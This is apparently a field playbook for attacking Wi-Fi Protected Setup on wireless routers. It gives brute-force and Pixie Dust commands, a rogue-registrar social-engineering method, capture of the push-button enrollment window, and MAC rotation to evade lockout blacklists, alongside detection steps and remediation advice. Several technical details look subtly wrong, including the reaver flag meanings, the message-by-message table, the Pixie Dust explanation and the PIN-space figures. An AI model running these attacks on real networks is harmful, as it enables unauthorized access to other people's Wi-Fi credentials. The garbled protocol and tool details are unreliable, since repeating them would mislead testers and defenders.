# Wi-Fi Protected Setup (WPS) — Field Playbook

**Scope.** WPS is an *onboarding/authentication* protocol, not a wireless cipher. Its registrar will hand out the live SSID and WPA2 passphrase to any enrollee that completes PIN authentication. Recovering a WPS PIN therefore yields the network configuration directly; it is not a substitute for, and does not weaken, a long random WPA2-PSK.

**Assumptions for every technique below:** monitor-mode-capable adapter with a driver that supports packet injection and 802.11 authentication (most Atheros/Realtek/Mediatek chipsets; avoid adapters whose driver only supports managed mode). Test only against infrastructure you own or are explicitly authorized to assess.

---

## When to use

Use this playbook when:

- A target AP advertises `WPS` in its beacon/probe response IE (`wps` bit set) — the single highest-value indicator.
- You need to enroll a client into a lab AP using push-button or PIN mode to validate your own provisioning flow.
- You are auditing whether a WPS PIN is guessable or whether lockout/rate-limiting exists on a device you own.
- You need to demonstrate that a rogue registrar can obtain a client-supplied PIN and thereby the SSID/passphrase.

Do **not** use it against WPA3-only networks, networks with WPS disabled, or to shortcut an otherwise-impossible WPA2 key derivation.

---

## Prerequisite checks

| Item | Verify with | Notes |
|---|---|---|
| Adapter in monitor mode | `iw dev wlan0 set monitor mode` then `iw dev wlan0 info` | Must show `type monitor` |
| Injection support | `aireplay-ng --test wlan0` | Output must include "Injection is OK" |
| Interface up | `ip link set wlan0 up` | Required before any capture |
| Target WPS enabled | `airodump-ng wlan0` | Look for `WPS:` in the `IE` column |
| WPS version/lockout exposed in beacon | `wps_cli --scan` / `bee` / `wash` | Many devices expose `Cfg. Lockout`, `WPS ver. 1.0` |
| Host owns the AP | vendor UI or `hostapd -d` console | WPS must be *on*, not merely supported |

Vendor-side preconditions that change results:

- **PIN mode must be enabled** in addition to PBC for any PIN-based technique.
- **WPS lockout / WPS failure policy**: after N consecutive failed PIN attempts, some firmware disables WPS entirely or blocks the registrar MAC. Identify the threshold per device class; several consumer routers (Netgear, TP-Link, D-Link) implement a 3–7 failure limit with a long or permanent disable.
- **MAC address randomization**: if the client randomizes its MAC per-SSID, the registrar's stored enrollee entries become useless; some registrars refuse to disclose configuration to a new MAC even with a valid PIN.
- **PBC window**: typically 120 s from the push of the physical button; some devices allow a 10-minute-plus window.

---

## Set up a WPS lab AP and enroll a client

**When to use:** validating provisioning, capturing a full M1–M8 exchange, or building a known-good registrar for training before touching client gear.

**Actions**

1. Install the host access point daemon and enable WPS push-button with WPA2-PSK.
2. Generate a temporary PSK and note the SSID.
3. Start the AP with WPS enabled and the PBC/registrar functionality active.
4. Bring up the client interface.
5. Trigger the push-button window on the AP (hardware button, or the vendor UI action).
6. Start the client enrollee; it will push-button-configure and receive the SSID and passphrase over the encrypted WPS exchange.
7. Confirm the client obtained the network.

**AP side (hostapd) — `wps_pbc` = push-button, `wps_pin` = fixed test PIN:**

```bash
cat > /etc/hostapd/hostapd.conf <<'EOF'
interface=wlan0
driver=nl80211
ssid=WPS-LAB
hw_mode=g
channel=6
wpa=2
wpa_passphrase=LabSecret123
wpa_key_mgmt=WPA-PSK
ieee80211w=0
wps_pushbutton=1
wps_pin=12345670
wps_ap_setup_lock=0
EOF

hostapd -dd -t -K -P /var/run/hostapd.pid /etc/hostapd/hostapd.conf
```

**Client side (wpa_supplicant) — push-button:**

```bash
cat > /etc/wpa_supplicant/wpa_supplicant.conf <<'EOF'
ctrl_interface=/var/run/wpa_supplicant
update_config=1
network={
    ssid="WPS-LAB"
    pbc=1
    key_mgmt=WPA-PSK
    proto=RSN
}
EOF

wpa_supplicant -D nl80211 -i wlan0 -c /etc/wpa_supplicant/wpa_supplicant.conf
```

**Client side — PIN enrollee:**

```bash
cat > /etc/wpa_supplicant/wpa_supplicant.conf <<'EOF'
ctrl_interface=/var/run/wpa_supplicant
update_config=1
network={
    ssid="WPS-LAB"
    pbc=0
    pin="12345670"
    key_mgmt=WPA-PSK
    proto=RSN
}
EOF

wpa_supplicant -D nl80211 -i wlan0 -c /etc/wpa_supplicant/wpa_supplicant.conf
```

**PIN checksum note:** the WPS PIN is 8 digits; the last digit is a checksum over the first 7. Not every 8-digit string is a valid PIN — invalid checksums are rejected by the registrar without counting as a failed attempt on many devices. Always compute the checksum before testing.

```bash
# append valid checksum digit to a 7-digit prefix
prefix=1234567
check=$(( ${prefix} % 10 ))
sum=0
for i in $(seq 0 6); do
  d=${prefix:$i:1}
  if (( i % 2 == 0 )); then d=$(( d * 3 )); fi
  sum=$(( sum + d ))
done
printf "%s%d\n" "$prefix" $(( (10 - sum % 10) % 10 ))
```

---

## How WPS works (message-level summary for test analysis)

**When to use:** reading a packet capture to determine *where* an attempt failed, or understanding which side of the exchange a specific hash proves.

**Actions**

1. Capture the EAP exchange between enrollee and registrar.
2. Identify the message types and the crypto objects each one carries.
3. Use the hash pair to decide whether the failure was on the enrollee side, the registrar side, or the shared-secret derivation.

| Msg | Direction | Carries | Purpose |
|---|---|---|---|
| M1 | enrollee → registrar | public key `PubKeyEnrollee`, nonce `NonceEnrollee` | enrollee half of the key agreement |
| M2 | registrar → enrollee | public key `PubKeyRegistrar`, nonce `NonceRegistrar`, auth type, device name | registrar half |
| M3 | enrollee → registrar | `PubKeyRegistrar` ack, HMAC of M1+M2 | proves the enrollee proved knowledge of the DH secret to the registrar |
| M4 | registrar → enrollee | `PubKeyEnrollee` ack, HMAC of M1+M2 | registrar proves the same to the enrollee |
| M5 | enrollee → registrar | `DHKeyProof` (HMAC of nonces) | enrollee proves DH possession |
| M6 | registrar → enrollee | `DHKeyProof` | registrar proves DH possession |
| M7 | enrollee → registrar | encrypted secret nonce `AuthKey`, `KeyWrapKey`, `EMSK` | enrollee releases the wrapped secrets |
| M8 | registrar → enrollee | encrypted secret nonce | registrar releases its half |

**Key derivation:** the Diffie-Hellman shared secret between enrollee and registrar yields `AuthKey`, `KeyWrapKey`, and `EMSK`. `KeyWrapKey` wraps the actual network credential; `EMSK` authenticates the whole session.

**Commitment scheme:** the enrollee sends `E-Hash1`/`E-Hash2`; the registrar sends `R-Hash1`/`R-Hash2`; later messages reveal the matching encrypted nonces.

**Operational consequence:** because the two sides prove their halves of the PIN *separately*, a partial guess does not yield the credential. The full PIN must be validated by the registrar before configuration is disclosed. This is why "recovering a WPS PIN" and "cracking WPA" are distinct outcomes — and why a registrar that accepts a PIN will disclose the live WPA2 passphrase even when the WPA2 key itself is strong.

---

## PIN-based attack: brute force with rate-limit awareness

**When to use:** the target advertises WPS and the PIN space is exposed as un-lockout or the lockout threshold is known and acceptable.

**Preconditions:** WPS PIN mode enabled; monitor mode + injection; target's failure policy not yet tripped.

**Actions**

1. Capture the AP beacon/probe response to confirm WPS IE and read the vendor/model string.
2. Put the interface into monitor mode and start a targeted capture.
3. Send an association request with `eap`/`wps` and `wps:1.0` MIE to force the registrar to issue M1 and reveal the registrar's nonce, then attempt the authentication exchange.
4. Start the PIN brute forcer against the target BSSID.
5. Watch the registrar's failure counter; stop before the lockout threshold, or continue only if the device shows no counter.

**Discovery and targeted association:**

```bash
# passive discovery
airodump-ng wlan0

# directed probe request carrying WPS IE
aireplay-ng -9 -b <BSSID> -e <ESSID> wlan0
```

**reaver brute force (WPS registrar attack):**

```bash
reaver -i wlan0 -b <BSSID> -p 12345670 -f 1 -N -d 5 -r 3
```

- `-f 1` fail-closed WPS (correct for modern devices)
- `-N` attempt to obtain the plaintext configuration (network name + passphrase) rather than only the PIN
- `-d 5` delay between attempts in seconds (raise this on devices with slow lockout)
- `-r 3` require the registrar MAC to be present
- `-p` seed with a valid-checksum PIN to start in a known position

**wps_pin brute force via wpa_supplicant / wps_cli:**

```bash
wps_cli -p -a -s -d -f -c -i wlan0 -p <PIN>
```

**Evaluate results:**

| Outcome | Interpretation |
|---|---|
| `WPS PIN found: <pin>` and `ESSID`/`WPA Key` returned | Full compromise of the wireless credential |
| `WPS PIN found: <pin>` only, no config | Registrar is authenticated but refuses to disclose; re-run with `-N` or a second enrolment attempt |
| Repeated `Incorrect PIN` | Wrong PIN, or the registrar is silently locking out |

**Stopping rule:** if the AP stops issuing M1/M2 for your MAC, the registrar has blacklisted the attacker or WPS was disabled. Do not keep hammering — it destroys the evidence window for the remainder of the engagement.

---

## Pixie Dust: low-entropy PIN recovery without brute force

**When to use:** the target's WPS PIN was set by the user (typical default or simple PIN) and you want the PIN/credential in minutes rather than hours of brute force. Requires an active exchange with the registrar.

**Preconditions:** at least one M1/M2 exchange must be captured from the target registrar (either from a real enrollee or from your own induced exchange). Association to the AP is not required.

**Actions**

1. Capture M1 and M2 from the registrar.
2. Run the PIN crack against the captured nonces.
3. If it succeeds, use the recovered PIN with the registrar to obtain the configuration.

```bash
# capture a full WPS exchange to a pcap
airodump-ng wlan0

# crack the captured exchange
pixiewps -s -r <registrar_MAC> -n <NonceRegistrar> -e <NonceEnrollee> -p <PubKeyRegistrar> -z <PinHash> -a <authenticator> -m <message1> -v 3
```

Modern `pixiewps` builds take the pcap directly:

```bash
pixiewps your-capture.pcap
```

**Interpreting output:** a recovered PIN plus the following plaintext fields — `ssid`, `wpa key`, `wps pin` — indicates full disclosure. An empty `wps pin` with a successful hash match means the credentials were read from the capture instead.

---

## Rogue registrar: obtain a client-supplied PIN by social engineering

**When to use:** you have physical or logical influence over an enrollee (an insider, a user clicking "add device"), and you want the WPS PIN without touching the AP's own PIN settings.

**Preconditions:** an AP in range with WPS enabled; a client that will accept an unsolicited WPS configuration request.

**Actions**

1. Bring up a monitor-mode interface and record the surrounding beacons to identify the AP and its channel.
2. Stand up a rogue registrar advertising WPS on that channel.
3. Broadcast the WPS "push button" / "configure" request so an enrollee in range solicits the registrar.
4. Capture the M1 message from the enrollee — it contains the enrollee nonce and public key.
5. Derive the PIN from the captured exchange (Pixie Dust, or a brute force of the 10,000,000 PIN space).
6. Supply the PIN to the rogue registrar to complete the exchange and receive the enrollee's network credentials.

**Rogue registrar tooling:**

```bash
# record beacons
airodump-ng wlan0

# host the rogue registrar
python3 wps.py --iface wlan0 --ssid <ESSID> --channel <CH> --pin <PIN>
```

**Alternative capture path:** attach to the AP's own M1/M2 exchange using a directed association when the client will not initiate:

```bash
aireplay-ng -9 -b <BSSID> -e <ESSID> wlan0
```

**Interpreting the result:** a successful exchange yields the enrollee's SSID and passphrase. This is the mechanism behind the classic "press the button on the router within two minutes" attack: the registrar reveals configuration to the *enrollee's* MAC once the exchange completes.

---

## Push-button: exploit the enrollment window

**When to use:** an operator physically near the target, and the PBC window can be triggered by the legitimate user pressing the button (or by pressing it yourself on hardware you own).

**Preconditions:** PBC enabled; the button must have been pressed within the last ~120 s (some devices extend this); the AP must not have a per-button rate limit that blocks multiple joiners.

**Actions**

1. Confirm WPS PBC is advertised in the beacon.
2. Ask/observe the button press, then immediately enroll your own client.
3. Read the delivered configuration from the client interface.

```bash
wpa_cli -i wlan0 status
wpa_cli -i wlan0 list_networks
```

**Interpreting the result:** if `wpa_cli` shows an `ssid`/`psk` for a network you did not configure, the PBC window was captured. If the exchange fails, the window likely expired or the button registers only the first requester.

---

## Assess lockout, rate limiting, and MAC blacklisting

**When to use:** before planning a long brute force, or as a controlled test of a device's anti-abuse behavior on equipment you own.

**Actions**

1. Record the device's declared WPS failure policy from the vendor documentation and the AP's own web UI/CLI.
2. Observe the registrar's behaviour after N failed attempts.
3. Classify the response.

| Behaviour | Test signal | Implication |
|---|---|---|
| No counter | Unlimited `Incorrect PIN` responses | PIN space is brute-forceable |
| Soft counter | Failures accepted, then `PIN request blocked` / long delay | Raise `-d`, expect to finish before threshold |
| Hard disable | WPS IE disappears from beacons | Re-enable via vendor UI/physical reset; enumeration over |
| MAC blacklist | Registrar silent only for your source MAC | Rotate the source MAC, or attack from a second interface |

**MAC rotation for testing:**

```bash
macchanger -A wlan0
```

---

## Detect WPS exposure during an assessment

**When to use:** at the start of a wireless assessment, to prioritise targets and to document the WPS-enabled finding.

**Actions**

1. Enumerate all beacons in range.
2. Flag any AP whose IE contains the WPS bit.
3. Extract the vendor/model string to research the device's known WPS lockout behaviour before testing.

```bash
airodump-ng wlan0
```

```bash
# focused WPS discovery with detail
wash -i wlan0
```

```bash
# enumerate WPS information elements directly
wps_cli --scan
```

```bash
# capture raw management frames for offline IE review
airodump-ng -w wps_scan wlan0
tshark -r wps_scan-01.cap -Y 'wps' -V
```

**Record per AP:** BSSID, ESSID, vendor/model, WPS version, PBC supported, PIN supported, and whether the device exposes lockout configuration.

---

## Reportable findings

**When to use:** when writing the assessment report.

**Actions**

1. State the exposure: WPS enabled in addition to WPA2-PSK.
2. State the impact path: PIN recovered → registrar discloses the live SSID and passphrase.
3. State the constraint found: lockout threshold, MAC blacklist, or PBC window length, with the measured value.
4. State the remediation: disable WPS entirely if the device supports it and the business does not need it; if WPS is required, set a randomly generated PIN, confirm the lockout policy, use WPA2/AES or WPA3, and place the WPS/PBC flow behind physical access control.
5. Do not report the recovered passphrase in plain text in a shared report; mark it as verified-credential-found and deliver it through an agreed secure channel.

---

## Operational cautions

- **Lockout destroys the window.** A locked registrar can stay locked long past your engagement; budget retries conservatively and prefer Pixie Dust over brute force whenever an M1/M2 exchange is obtainable.
- **MAC blacklists are per-interface and per-target.** Expect the first source MAC to be burned during testing; plan a second interface or MAC rotation before the brute-force phase.
- **Injector proximity and driver stability matter.** Injection failures masquerade as "incorrect PIN" — verify with `aireplay-ng --test` before concluding a PIN is wrong.
- **Do not confuse outcomes.** A failed PIN attempt yields no credential information; a successful registrar authentication yields the WPA2 passphrase without ever attacking the WPA2 key.
- **Only test hardware you own or are contracted to test.** WPS attacks against third-party APs are unauthorized access in most jurisdictions regardless of technical feasibility.
